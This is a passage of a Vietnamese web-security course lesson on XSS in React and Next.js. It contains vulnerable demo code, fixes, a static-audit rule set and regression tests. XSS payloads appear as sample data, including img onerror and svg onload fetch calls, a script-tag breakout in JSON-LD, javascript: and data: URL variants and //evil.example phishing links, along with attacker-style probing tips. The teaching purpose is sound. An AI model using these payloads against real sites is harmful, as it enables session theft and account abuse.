    set innerHTML(val) { rawHtml = String(val); },
    set textContent(val) { rawHtml = escapeHtml(val); },
    toHtml() { return &#96;&lt;&#36;{tag}&gt;&#36;{rawHtml}&lt;/&#36;{tag}&gt;&#96;; }
  };
}

<span class="tok-comment">// Lỗi hay gặp: dùng danh sách đen startsWith('javascript:') để lọc href</span>
function naiveHrefCheck(url) {
  if (typeof url !== 'string' || url.startsWith('javascript:')) return '#';
  return url;
}

function handleSsrRequest(method, targetUrl, body = null) {
  const url = new URL(targetUrl, 'http://127.0.0.1:18522');

  if (url.pathname === '/profile-safe') {
    const bio = url.searchParams.get('bio') ?? '';
    return renderToHtml(el('div', { class: 'bio' }, bio));
  }
  if (url.pathname === '/profile-danger') {
    const bio = url.searchParams.get('bio') ?? '';
    return renderToHtml(el('div', { class: 'bio', dangerouslySetInnerHTML: { __html: bio } }));
  }
  if (url.pathname === '/link-naive') {
    const website = url.searchParams.get('website') ?? '';
    return renderToHtml(el('a', { href: naiveHrefCheck(website) }, 'Visit profile'));
  }
  if (url.pathname === '/card-spread' &amp;&amp; method === 'POST') {
    const apiProps = JSON.parse(body);
    return renderToHtml(el('div', { class: 'card', ...apiProps }, 'Default text'));
  }
  if (url.pathname === '/product-jsonld') {
    const name = url.searchParams.get('name') ?? 'Lab Kit';
    const jsonLd = JSON.stringify({ '@context': 'https://schema.org', '@type': 'Product', name });
    return renderToHtml(
      el('script', { type: 'application/ld+json', dangerouslySetInnerHTML: { __html: jsonLd } })
    );
  }
  return 'Not found';
}

const payload = '&lt;img src=x onerror="fetch(&#92;'/api/steal&#92;')"&gt;';
console.log('[A] JSX auto-escape (SAFE):');
console.log('   ', handleSsrRequest('GET', &#96;/profile-safe?bio=&#36;{encodeURIComponent(payload)}&#96;));

console.log('[B] dangerouslySetInnerHTML (VULNERABLE):');
console.log('   ', handleSsrRequest('GET', &#96;/profile-danger?bio=&#36;{encodeURIComponent(payload)}&#96;));

for (const trickyUrl of ['  JaVaScRiPt:alert(1)', 'java&#92;tscript:alert(1)']) {
  console.log(&#96;[C] Naive href blacklist with &#36;{JSON.stringify(trickyUrl)} (VULNERABLE):&#96;);
  console.log('   ', handleSsrRequest('GET', &#96;/link-naive?website=&#36;{encodeURIComponent(trickyUrl)}&#96;));
}

const boxRef = { current: createMockDomNode('div') };
boxRef.current.innerHTML = payload;
console.log('[D] Direct DOM ref.current.innerHTML (VULNERABLE):');
console.log('   ', boxRef.current.toHtml());

const spreadBody = JSON.stringify({
  title: 'Room B301',
  dangerouslySetInnerHTML: { __html: '&lt;svg onload="fetch(&#92;'/api/promote&#92;')"&gt;' }
});
console.log('[E] Prop spreading {...apiProps} (VULNERABLE):');
console.log('   ', handleSsrRequest('POST', '/card-spread', spreadBody));

const breakoutName = 'Lab Kit &lt;/script&gt;&lt;script&gt;fetch("/api/admin")&lt;/script&gt;';
console.log('[F] Next.js JSON-LD with raw JSON.stringify (VULNERABLE):');
console.log('   ', handleSsrRequest('GET', &#96;/product-jsonld?name=&#36;{encodeURIComponent(breakoutName)}&#96;));

console.log('[G] JSON-spoofed fake React element (BLOCKED by $$typeof Symbol):');
const spoofedFromJson = JSON.parse(
  '{"type":"div","props":{"dangerouslySetInnerHTML":{"__html":"&lt;img src=x onerror=alert(1)&gt;"}}}'
);
try {
  renderToHtml(el('section', {}, spoofedFromJson));
} catch (err) {
  console.log('   ', err.message);
}</code></pre>

<div class="out">[A] JSX auto-escape (SAFE):
    &lt;div class="bio"&gt;&amp;lt;img src=x onerror=&amp;quot;fetch(&amp;#x27;/api/steal&amp;#x27;)&amp;quot;&amp;gt;&lt;/div&gt;
[B] dangerouslySetInnerHTML (VULNERABLE):
    &lt;div class="bio"&gt;&lt;img src=x onerror="fetch('/api/steal')"&gt;&lt;/div&gt;
[C] Naive href blacklist with "  JaVaScRiPt:alert(1)" (VULNERABLE):
    &lt;a href=&quot;  JaVaScRiPt:alert(1)&quot;&gt;Visit profile&lt;/a&gt;
[C] Naive href blacklist with "java&#92;tscript:alert(1)" (VULNERABLE):
    &lt;a href=&quot;java	script:alert(1)&quot;&gt;Visit profile&lt;/a&gt;
[D] Direct DOM ref.current.innerHTML (VULNERABLE):
    &lt;div&gt;&lt;img src=x onerror="fetch('/api/steal')"&gt;&lt;/div&gt;
[E] Prop spreading {...apiProps} (VULNERABLE):
    &lt;div class="card" title="Room B301"&gt;&lt;svg onload="fetch('/api/promote')"&gt;&lt;/div&gt;
[F] Next.js JSON-LD with raw JSON.stringify (VULNERABLE):
    &lt;script type="application/ld+json"&gt;{"@context":"https://schema.org","@type":"Product","name":"Lab Kit &lt;/script&gt;&lt;script&gt;fetch(&#92;"/api/admin&#92;")&lt;/script&gt;"}&lt;/script&gt;
[G] JSON-spoofed fake React element (BLOCKED by $$typeof Symbol):
    Blocked invalid React element (missing $$typeof Symbol)</div>

<p>Đọc kỹ từ <code>[A]</code> tới <code>[G]</code>: ở <code>[D]</code>, gán thẳng <code>ref.current.innerHTML</code> trong <code>useEffect</code> bơm nguyên thẻ <code>&lt;img onerror=...&gt;</code> y hệt <code>dangerouslySetInnerHTML</code>. Ở <code>[E]</code>, lập trình viên không hề gõ chữ <code>dangerouslySetInnerHTML</code> nào trong component — chính kẻ xấu đã tuồn nó vào qua body JSON nhờ cú pháp <code>{...apiProps}</code>. Còn ở <code>[F]</code>, <code>JSON.stringify()</code> thản nhiên in nguyên <code>&lt;/script&gt;&lt;script&gt;...</code> giữa thẻ JSON-LD!</p>

<h4>Demo 2: Vá dứt điểm cả năm cửa thoát hiểm</h4>
<p>Giờ chạy <code>node chay/sec-2-2-react/02-va-react-nextjs.mjs</code> và xem năm hàm vá (<code>highlightToNodes</code>, <code>safeReactHref</code>, <code>setRefTextSafely</code>, <code>pickCardProps</code>, <code>safeJsonLd</code>) xử lý gọn từng đòn tấn công:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Tệp : chay/sec-2-2-react/02-va-react-nextjs.mjs (5 hàm vá cốt lõi — bản đầy đủ nằm trong thư mục)</span>
<span class="tok-comment">// Chạy: node chay/sec-2-2-react/02-va-react-nextjs.mjs</span>

<span class="tok-comment">// VÁ 1: Tô sáng từ khoá bằng mảng nút JSX &lt;mark&gt; — KHÔNG dùng dangerouslySetInnerHTML</span>
export function highlightToNodes(text, keyword) {
  const source = String(text ?? '');
  const query = String(keyword ?? '');
  if (!query) return [source];
  const lower = source.toLowerCase();
  const target = query.toLowerCase();
  const nodes = [];
  let cursor = 0;
  let matchAt = lower.indexOf(target, cursor);
  while (matchAt !== -1) {
    if (matchAt &gt; cursor) nodes.push(source.slice(cursor, matchAt));
    nodes.push(el('mark', {}, source.slice(matchAt, matchAt + query.length)));
    cursor = matchAt + query.length;
    matchAt = lower.indexOf(target, cursor);
  }
  if (cursor &lt; source.length) nodes.push(source.slice(cursor));
  return nodes;
}

<span class="tok-comment">// VÁ 2: Allowlist giao thức cho href/src — chặn ký tự điều khiển, javascript:, data:, // và /&#92;</span>
const ALLOWED_PROTOCOLS = new Set(['http:', 'https:', 'mailto:']);

export function safeReactHref(rawUrl) {
  if (typeof rawUrl !== 'string') return '#';
  if (/[&#92;u0000-&#92;u001f&#92;u007f]/.test(rawUrl)) return '#';
  const cleaned = rawUrl.trim();
  if (!cleaned) return '#';
  if (/^&#92;/(?![&#92;/&#92;&#92;])/.test(cleaned)) return cleaned;
  try {
    const parsed = new URL(cleaned);
    return ALLOWED_PROTOCOLS.has(parsed.protocol) ? parsed.href : '#';
  } catch {
    return '#';
  }
}

<span class="tok-comment">// VÁ 3: Khi bắt buộc dùng DOM ref trong useEffect, luôn ghi textContent thay vì innerHTML</span>
export function setRefTextSafely(ref, text) {
  if (ref?.current) ref.current.textContent = String(text ?? '');
}

<span class="tok-comment">// VÁ 4: Chỉ chọn tường minh các prop cho phép — tuyệt đối không {...untrustedApiObject}</span>
export function pickCardProps(raw) {
  const safe = {};
  if (typeof raw?.title === 'string') safe.title = raw.title.slice(0, 120);
  if (typeof raw?.['data-room'] === 'string' &amp;&amp; /^[A-Z0-9-]{1,16}$/.test(raw['data-room'])) {
    safe['data-room'] = raw['data-room'];
  }
  return safe;
}

<span class="tok-comment">// VÁ 5: Thoát &lt;, &gt;, &amp; (chặn vỡ thẻ &lt;script&gt;) + U+2028/U+2029 (phòng parser JS cũ)</span>
export function safeJsonLd(data) {
  return JSON.stringify(data)
    .replaceAll('&lt;', '&#92;&#92;u003c')
    .replaceAll('&gt;', '&#92;&#92;u003e')
    .replaceAll('&amp;', '&#92;&#92;u0026')
    .replaceAll('&#92;u2028', '&#92;&#92;u2028')
    .replaceAll('&#92;u2029', '&#92;&#92;u2029');
}

const element = Symbol.for('react.element');
function escapeText(value) {
  return String(value).replaceAll('&amp;', '&amp;amp;').replaceAll('&lt;', '&amp;lt;').replaceAll('&gt;', '&amp;gt;');
}

// Text and mark nodes only, for the local tests.
export function el(type, props, ...children) {
  return { &#36;&#36;typeof: element, type, props, children: children.flat() };
}
export function renderToHtml(node) {
  if (Array.isArray(node)) return node.map(renderToHtml).join('');
  if (typeof node === 'string') return escapeText(node);
  if (node?.&#36;&#36;typeof !== element || node.type !== 'mark') throw new Error('Invalid element');
  return '&lt;mark&gt;' + renderToHtml(node.children) + '&lt;/mark&gt;';
}
export function createMockDomNode() {
  let text = '';
  return {
    set textContent(value) { text = escapeText(value); },
    toHtml() { return '&lt;div&gt;' + text + '&lt;/div&gt;'; }
  };
}</code></pre>

<div class="out">[Fix 1] Safe JSX highlight (no dangerouslySetInnerHTML):
    &lt;p class="snippet"&gt;Room &lt;mark&gt;B301&lt;/mark&gt; &amp;lt;img src=x onerror=alert(1)&amp;gt;&lt;/p&gt;
[Fix 2] safeReactHref allowlist test matrix:
    "https://labflow.local/docs"                 =&gt; &lt;a href=&quot;https://labflow.local/docs&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "/rooms/B301"                                =&gt; &lt;a href=&quot;/rooms/B301&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "mailto:support@labflow.local"               =&gt; &lt;a href=&quot;mailto:support@labflow.local&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "javascript:alert(1)"                        =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "  JaVaScRiPt:alert(1)"                      =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "java&#92;tscript:alert(1)"                      =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;"   =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "//evil.example/phish"                       =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
    "/&#92;&#92;evil.example/phish"                      =&gt; &lt;a href=&quot;#&quot; rel="noopener noreferrer"&gt;Visit link&lt;/a&gt;
[Fix 3] Safe DOM ref via textContent (no innerHTML):
    &lt;div&gt;&amp;lt;img src=x onerror=&amp;quot;fetch(&amp;#x27;/api/steal&amp;#x27;)&amp;quot;&amp;gt;&lt;/div&gt;
[Fix 4] Explicit prop allowlist (pickCardProps):
    &lt;div class="card" title="Room B301" data-room="B301"&gt;Room B301&lt;/div&gt;
[Fix 5] Safe JSON-LD serialization (safeJsonLd):
    &lt;script type="application/ld+json"&gt;{"@context":"https://schema.org","@type":"Product","name":"Lab Kit &#92;u003c/script&#92;u003e&#92;u003cscript&#92;u003efetch(&#92;"/api/admin&#92;")&#92;u003c/script&#92;u003e"}&lt;/script&gt;</div>

<h4>Demo 3: Tự động phát hiện XSS trong codebase bằng công cụ quét tĩnh (Static Audit)</h4>
<p>Ở dự án hàng trăm tệp TSX, không ai ngồi soi từng dòng bằng mắt thường. Hãy chạy <code>node chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs</code> để thấy nguyên lý quét tĩnh (y hệt luật ESLint <code>react/no-danger</code> và Semgrep trong CI) quét 6 tệp mẫu trong nháy mắt — bắt đủ 6 cảnh báo ở các component có lỗ và để <code>SafeProfileLink.tsx</code> sạch bong:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Tệp : chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs (bộ luật quét tĩnh)</span>
<span class="tok-comment">// Chạy: node chay/sec-2-2-react/03-quet-codebase-tim-xss.mjs</span>
const RULES = [
  { id: 'REACT_DANGEROUS_HTML', severity: 'HIGH',   pattern: /dangerouslySetInnerHTML/ },
  { id: 'REACT_DYNAMIC_HREF',   severity: 'HIGH',   pattern: /&#92;bhref=&#92;{(?!&#92;s*safeReactHref&#92;()[^}]+&#92;}/ },
  { id: 'DOM_REF_INNERHTML',    severity: 'HIGH',   pattern: /&#92;.current&#92;.innerHTML&#92;s*=/ },
  { id: 'JSX_SPREAD_PROPS',     severity: 'MEDIUM', pattern: /&lt;[a-z][a-z0-9]*&#92;b[^&gt;]*&#92;{&#92;.&#92;.&#92;.[a-zA-Z0-9_.]+&#92;}/ },
  { id: 'SSR_RAW_JSON_SCRIPT',  severity: 'HIGH',   pattern: /JSON&#92;.stringify&#92;(/,
    contextPattern: /application&#92;/ld&#92;+json|__INITIAL_STATE__/ }
];</code></pre>

<div class="out">[HIGH] REACT_DANGEROUS_HTML at src/components/BioCard.tsx:2
  code: return &lt;div dangerouslySetInnerHTML={{ __html: bioHtml }} /&gt;;
  fix : Remove if plain JSX works, or sanitize with DOMPurify/sanitize-html (Lesson 2.3).
[HIGH] REACT_DYNAMIC_HREF at src/components/ProfileLink.tsx:2
  code: return &lt;a href={user.website} target="_blank" rel="noopener noreferrer"&gt;Website&lt;/a&gt;;
  fix : Wrap dynamic href values with safeReactHref() allowlist validator.
[HIGH] DOM_REF_INNERHTML at src/components/TooltipBox.tsx:2
  code: if (boxRef.current) boxRef.current.innerHTML = noteFromQuery;
  fix : Use textContent or React state/JSX instead of ref.current.innerHTML.
[MEDIUM] JSX_SPREAD_PROPS at src/components/RoomBadge.tsx:2
  code: return &lt;div {...apiProps}&gt;Room B301&lt;/div&gt;;
  fix : Destructure explicit allowlisted props instead of spreading untrusted objects.
[HIGH] REACT_DANGEROUS_HTML at src/app/products/[id]/page.tsx:2
  code: return &lt;script type="application/ld+json" dangerouslySetInnerHTML={{ __html: jsonLd }} /&gt;;
  fix : Remove if plain JSX works, or sanitize with DOMPurify/sanitize-html (Lesson 2.3).
[HIGH] SSR_RAW_JSON_SCRIPT at src/app/products/[id]/page.tsx:1
  code: const jsonLd = JSON.stringify({ "@type": "Product", name: product.name });
  fix : Escape &lt;, &gt;, &amp;, U+2028, U+2029 with safeJsonLd() before injecting into &lt;script&gt;.
Audit complete: 6 finding(s) across 6 files.</div>

<p>Để ý kỹ dòng kết luận: <code>6 finding(s) across 6 files</code> nghĩa là có <strong>6 cảnh báo nằm trong 5 tệp có lỗi</strong> (riêng <code>src/app/products/[id]/page.tsx</code> dính 2 luật: <code>REACT_DANGEROUS_HTML</code> và <code>SSR_RAW_JSON_SCRIPT</code>), còn con số <code>6 files</code> là tổng số tệp được quét — bao gồm cả tệp <code>SafeProfileLink.tsx</code> sạch lỗi.</p>

<h4>Demo 4: Khoá chặt các bản vá bằng test hồi quy tự động</h4>
<p>Chạy <code>node --test chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</code> để đảm bảo không lần sửa code nào sau này vô tình mở lại một trong năm cửa thoát hiểm:</p>

<pre><code class="language-javascript"><span class="tok-comment">// Tệp : chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</span>
<span class="tok-comment">// Chạy: node --test chay/sec-2-2-react/04-test-hoi-quy-react-xss.mjs</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  el, renderToHtml, createMockDomNode, highlightToNodes,
  safeReactHref, setRefTextSafely, pickCardProps, safeJsonLd
} from './02-va-react-nextjs.mjs';

test('1. JSX text escapes angle brackets', () =&gt; {
  assert.equal(renderToHtml('&lt;mark&gt;'), '&amp;lt;mark&amp;gt;');
});

test('2. JSON cannot preserve the element symbol', () =&gt; {
  const copy = JSON.parse(JSON.stringify(el('mark', {}, 'Room')));
  assert.throws(() =&gt; renderToHtml(copy), /Invalid element/);
});

test('3. safeReactHref allows safe URLs and blocks javascript:, control chars, data:, // and /&#92;&#92;', () =&gt; {
  assert.equal(safeReactHref('https://labflow.local/rooms'), 'https://labflow.local/rooms');
  assert.equal(safeReactHref('/rooms/B301'), '/rooms/B301');
  assert.equal(safeReactHref('mailto:help@labflow.local'), 'mailto:help@labflow.local');
  for (const bad of ['javascript:alert(1)', '  JaVaScRiPt:alert(1)', 'java&#92;tscript:alert(1)',
    'java&#92;nscript:alert(1)', 'data:text/html,&lt;script&gt;alert(1)&lt;/script&gt;', '//evil.example/phish', '/&#92;&#92;evil.example/phish']) {
    assert.equal(safeReactHref(bad), '#');
  }
});

test('4. Highlight keeps literal text around the mark', () =&gt; {
  assert.equal(renderToHtml(highlightToNodes('Room &lt;B301&gt;', 'B301')),
    'Room &amp;lt;&lt;mark&gt;B301&lt;/mark&gt;&amp;gt;');
});

test('5. A ref receives text', () =&gt; {
  const current = createMockDomNode();
  setRefTextSafely({ current }, '&lt;mark&gt;');
  assert.equal(current.toHtml(), '&lt;div&gt;&amp;lt;mark&amp;gt;&lt;/div&gt;');
});

test('6. Card props keep only approved fields', () =&gt; {
  const card = { title: 'Room B301', 'data-room': 'B301' };
  assert.deepEqual(pickCardProps({ ...card, dangerouslySetInnerHTML: {}, onClick: true }), card);
});

test('7. JSON-LD escapes markup and line separators without losing data', () =&gt; {
  const data = { name: '&lt;/script&gt;&#92;u2028&#92;u2029' };
  const text = safeJsonLd(data);
  assert.doesNotMatch(text, /[&lt;&gt;&#92;u2028&#92;u2029]/);
  assert.deepEqual(JSON.parse(text), data);
});</code></pre>

<div class="out">✔ 1. JSX text escapes angle brackets (0.417875ms)
✔ 2. JSON cannot preserve the element symbol (0.221917ms)
✔ 3. safeReactHref allows safe URLs and blocks javascript:, control chars, data:, // and /&#92; (0.485667ms)
✔ 4. Highlight keeps literal text around the mark (0.081542ms)
✔ 5. A ref receives text (0.082542ms)
✔ 6. Card props keep only approved fields (0.363667ms)
✔ 7. JSON-LD escapes markup and line separators without losing data (0.114167ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 56.11975</div>

<h3>Bên Spring Boot / Java: cùng một mô hình tự escape và cửa thoát hiểm</h3>
<p>Nếu bạn cũng làm web dựng phía máy chủ bằng <strong>Spring Boot + Thymeleaf</strong>, tư duy hoàn toàn tương ứng 1-đối-1! Chú thích nhanh cú pháp Java: annotation <code>@Controller</code> đánh dấu lớp Spring MVC trả về tên trang HTML, <code>@GetMapping</code> gắn đường dẫn GET, còn <code>URI.create(str)</code> phân tích cú pháp URL để đọc <code>getScheme()</code> an toàn. Hệt như React tự escape <code>{bio}</code> còn <code>dangerouslySetInnerHTML</code> và <code>href</code> mở lỗ, bên Thymeleaf thuộc tính <code>th:text</code> tự thoát ký tự còn <code>th:utext</code> (unescaped text — chữ không thoát) và <code>th:href</code> chưa lọc mở đúng hai lỗ y chang. Tương tự, <code>th:inline="javascript"</code> kèm <code>/*[[&#36;{product}]]*/</code> trong Thymeleaf tự thoát <code>&lt;/script&gt;</code>, còn nhúng JSON thô bằng <code>th:utext</code> trong thẻ <code>&lt;script&gt;</code> sẽ tái hiện đúng lỗi vỡ thẻ JSON-LD của Next.js (đoạn dưới chỉ để minh hoạ, không chạy trong bài; cùng hành vi với Demo 1 và 2 ở trên):</p>

<pre><code class="language-java"><span class="tok-comment">// Minh hoạ Spring Boot + Thymeleaf (không chạy trong bài; cùng hành vi với Demo 1 &amp; 2 ở trên)</span>
@Controller
public class ProfileController {
  @GetMapping("/profile")
  public String profile(@RequestParam String bio, @RequestParam String website, Model model) {
    model.addAttribute("bio", bio);
    model.addAttribute("safeWebsite", safeHref(website));
    return "profile";
  }

  static String safeHref(String raw) {
    if (raw == null || raw.chars().anyMatch(c -&gt; c &lt; 0x20 || c == 0x7f)) return "#";
    String cleaned = raw.trim();
    if (cleaned.startsWith("/") &amp;&amp; !cleaned.startsWith("//") &amp;&amp; !cleaned.startsWith("/&#92;&#92;")) {
      return cleaned;
    }
    try {
      String scheme = URI.create(cleaned).getScheme();
      return ("http".equalsIgnoreCase(scheme) || "https".equalsIgnoreCase(scheme)
          || "mailto".equalsIgnoreCase(scheme)) ? cleaned : "#";
    } catch (IllegalArgumentException ex) {
      return "#";
    }
  }
}
<span class="tok-comment">/* Trong profile.html (Thymeleaf):
   AN TOÀN     : &lt;p th:text="&#36;{bio}"&gt;&lt;/p&gt;                              (giống {bio} trong React)
   CÓ LỖ HỔNG  : &lt;p th:utext="&#36;{bio}"&gt;&lt;/p&gt;                             (giống dangerouslySetInnerHTML)
   AN TOÀN     : &lt;a th:href="&#36;{safeWebsite}" rel="noopener"&gt;Link&lt;/a&gt;   (URL đã qua danh sách trắng)
   AN TOÀN     : &lt;script th:inline="javascript"&gt;const p = /*[[&#36;{product}]]*/ {};&lt;/script&gt;
*/</span></code></pre>

<h3>Góc kẻ xấu: cách săn XSS trên React/Next.js, sự cố thật và bài học từ dự án sinh viên</h3>
<p>Khi một kẻ xấu hoặc chuyên gia kiểm thử xâm nhập (<strong>pentester</strong>) kiểm tra một trang React hay Next.js, họ không mất công ném bừa <code>&lt;script&gt;alert(1)&lt;/script&gt;</code> vào các ô văn bản JSX thường. Họ đi thẳng vào đúng các cửa thoát hiểm:</p>
<ul>
  <li><strong>Lục gói JS trình duyệt (bundle) và source map:</strong> mở tab Sources trong DevTools, tìm chuỗi <code>dangerouslySetInnerHTML</code>, <code>.innerHTML</code>, <code>insertAdjacentHTML</code>, <code>router.push</code> và <code>window.location</code>.</li>
  <li><strong>Thử mọi ô nhập đường dẫn:</strong> mọi trường "Website", "Link tài liệu", "Ảnh đại diện", <code>?next=</code>, <code>?callbackUrl=</code> đều bị thử với <code>javascript:alert(1)</code>, <code>JaVaScRiPt:alert(1)</code>, <code>java&#92;tscript:alert(1)</code>, <code>data:text/html,...</code>, <code>//evil.example</code> và <code>/&#92;evil.example</code>.</li>
  <li><strong>Soi mã nguồn SSR &amp; thẻ JSON-LD:</strong> điền thử chuỗi vô hại có chứa <code>&lt;/script&gt;</code> vào tên sản phẩm, tiêu đề bài hoặc mô tả hồ sơ rồi bấm <em>View Page Source</em> xem thẻ <code>&lt;script type="application/ld+json"&gt;</code> có bị cắt ngang không.</li>
  <li><strong>Công cụ quét tự động:</strong> ESLint (<code>eslint-plugin-react</code> luật <code>react/no-danger</code> và luật lõi <code>no-script-url</code>), bộ luật React/Next.js của Semgrep, CodeQL truy vết luồng dữ liệu từ input tới DOM sink, và máy quét động OWASP ZAP (thực hành ở <a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</li>
</ul>

<p><strong>Ba dấu mốc bảo mật THẬT đã được xác minh trên React và Next.js:</strong></p>
<ul>
  <li><strong>Cơ chế <code>$$typeof</code> của React 0.14 (năm 2015):</strong> Ở các bản React đầu tiên, mỗi React Element chỉ là một object JavaScript thường không có <code>Symbol</code>. Các nhà nghiên cứu chỉ ra rằng nếu ứng dụng lỡ truyền một đối tượng JSON do kẻ xấu kiểm soát từ API hoặc cơ sở dữ liệu vào làm con (<code>children</code>) của component, kẻ xấu có thể làm giả một phần tử chứa <code>dangerouslySetInnerHTML</code> hoặc <code>&lt;iframe&gt;</code>. React 0.14 đã bổ sung <code>$$typeof: Symbol.for('react.element')</code> để chặn đứng trò làm giả phần tử qua JSON (từ React 19 nâng lên <code>Symbol.for('react.transitional.element')</code>).</li>
  <li><strong>Lỗi chèn tên thuộc tính SSR trong React — <code>CVE-2018-6341</code> (tháng 8/2018, <code>react-dom</code> 16.0.0–16.4.1):</strong> Khi dựng trang phía máy chủ, <code>ReactDOMServer</code> không kiểm chặt <em>tên thuộc tính</em> HTML lúc ứng dụng trải các khoá do người dùng kiểm soát (<code>{...userInput}</code>) lên thẻ JSX. Một tên thuộc tính độc hại có thể phá khung thẻ HTML và chèn mã JavaScript ngay từ máy chủ. Lỗi được vá riêng trên từng nhánh 16.x tại React <code>16.0.1</code>, <code>16.1.2</code>, <code>16.2.1</code>, <code>16.3.3</code> và <code>16.4.2</code> (hoặc nâng lên <code>&gt;= 16.4.2</code>) — và là lời cảnh báo nhớ đời về việc tuyệt đối không trải object lạ lên JSX.</li>
  <li><strong>Lỗi XSS trong <code>next/script</code> chế độ <code>beforeInteractive</code> của Next.js — <code>CVE-2026-44580</code> / <code>GHSA-gx5p-jg67-6x7h</code> (tháng 5/2026, Next.js <code>&gt;= 13.0.0, &lt; 15.5.16</code> và <code>&gt;= 16.0.0, &lt; 16.2.5</code>):</strong> Khi ứng dụng đưa dữ liệu chưa tin cậy vào kịch bản <code>beforeInteractive</code>, lỗi tuần tự hoá (serialization) lúc SSR cho phép kẻ xấu thoát khỏi ngữ cảnh thẻ script và chạy JavaScript tuỳ ý (vá tại Next.js <code>15.5.16</code> và <code>16.2.5</code>). Bài học: không bao giờ đưa dữ liệu người dùng vào thẻ <code>&lt;script&gt;</code>, đồng thời cập nhật bản vá framework đều đặn (Chương 8 nói kỹ về cập nhật thư viện và Dependabot).</li>
</ul>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật đang chạy production (14/11/2026):</strong> Ngay cả khi 100% component React trong frontend Next.js đều tự escape hoàn hảo, XSS vẫn có thể lọt vào qua một đường link <code>&lt;a href={attachmentUrl}&gt;</code> tưởng như hoàn toàn vô hại! Trong một dự án sinh viên thật, hai luồng cấp URL tải lên ký sẵn (presigned URL) lên kho lưu trữ đối tượng (<code>POST /files/presign</code> và <code>presignAttachment</code>) đã ký nguyên kiểu <code>Content-Type</code> do client tự khai mà không đi qua hàm kiểm <code>assertSafeUploadType</code> — khiến người dùng có thể tải lên tệp nội dung chủ động (HTML, SVG, JS) vào chung bucket media (được phát hiện khi soạn khoá Object Storage Chương 4 và tái hiện thành công trên MinIO lab; chưa ghi nhận dấu hiệu bị khai thác trên production). Khi frontend React hiển thị đường link tới tệp HTML/SVG đó, trình duyệt mở ra sẽ chạy thẳng mã độc! Đội dự án đã vá bằng hàm <code>safePresignContentType()</code> hạ mọi tệp HTML/SVG/JS/XML về <code>application/octet-stream</code> trước khi ký. Ta sẽ mổ xẻ bảo mật tải tệp lên ở <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Bài 6.2</a>.</div>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1 — Ba loại XSS</a></div><div class="lz-nsub">Phần nền: Stored, Reflected, DOM XSS, Same-Origin Policy và vì sao <code>HttpOnly</code> một mình không chặn được Session Riding.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Bài 2.2 — XSS trong React và Next.js (bạn đang ở đây)</div><div class="lz-nsub">Tự escape, dấu ấn <code>$$typeof</code> và năm cửa thoát hiểm thật: <code>dangerouslySetInnerHTML</code>, <code>href</code>, DOM ref, trải prop và JSON-LD SSR.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3 — Làm sạch HTML và Markdown</a></div><div class="lz-nsub">Khi bạn thực sự <em>phải</em> hiển thị bài viết giàu định dạng hay Markdown từ người dùng bằng DOMPurify và <code>sanitize-html</code>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4 — Content Security Policy (CSP)</a></div><div class="lz-nsub">Lớp phòng thủ thứ hai: CSP nonce, danh sách trắng script và Trusted Types đề phòng một lỗi XSS vẫn lọt lên production.</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Các khoá học liên quan trên web</div><div class="lz-nsub">Đọc thêm để nắm sâu nền tảng framework tại <a href="/courses/react">React</a>, <a href="/courses/nextjs">Next.js</a>, <a href="/courses/typescript">TypeScript</a> và <a href="/courses/spring-boot">Spring Boot</a>.</div></div></div>
</div>

<h3>Ở công ty làm thế nào</h3>
<p>Tại các đội ngũ Next.js + Express/Spring chuyên nghiệp, phòng chống XSS trong React được gài trọn vòng từ CI, duyệt PR, giám sát khi chạy tới quy trình ứng phó sự cố chứ không trông chờ trí nhớ của từng người:</p>
<ul>
  <li><strong>Chốt chặn Linter &amp; <code>CODEOWNERS</code> trong CI:</strong> Bật <code>react/no-danger: "error"</code> (từ <code>eslint-plugin-react</code>) và <code>no-script-url: "error"</code>. Bảo vệ tệp tiện ích bảo mật dùng chung (<code>src/lib/security.ts</code>) bằng GitHub <code>CODEOWNERS</code> và cấu hình kiểm PR tự động sao cho bất kỳ thay đổi nào thêm <code>dangerouslySetInnerHTML</code> hoặc chú thích <code>eslint-disable</code> đều bắt buộc người phụ trách bảo mật / senior duyệt.</li>
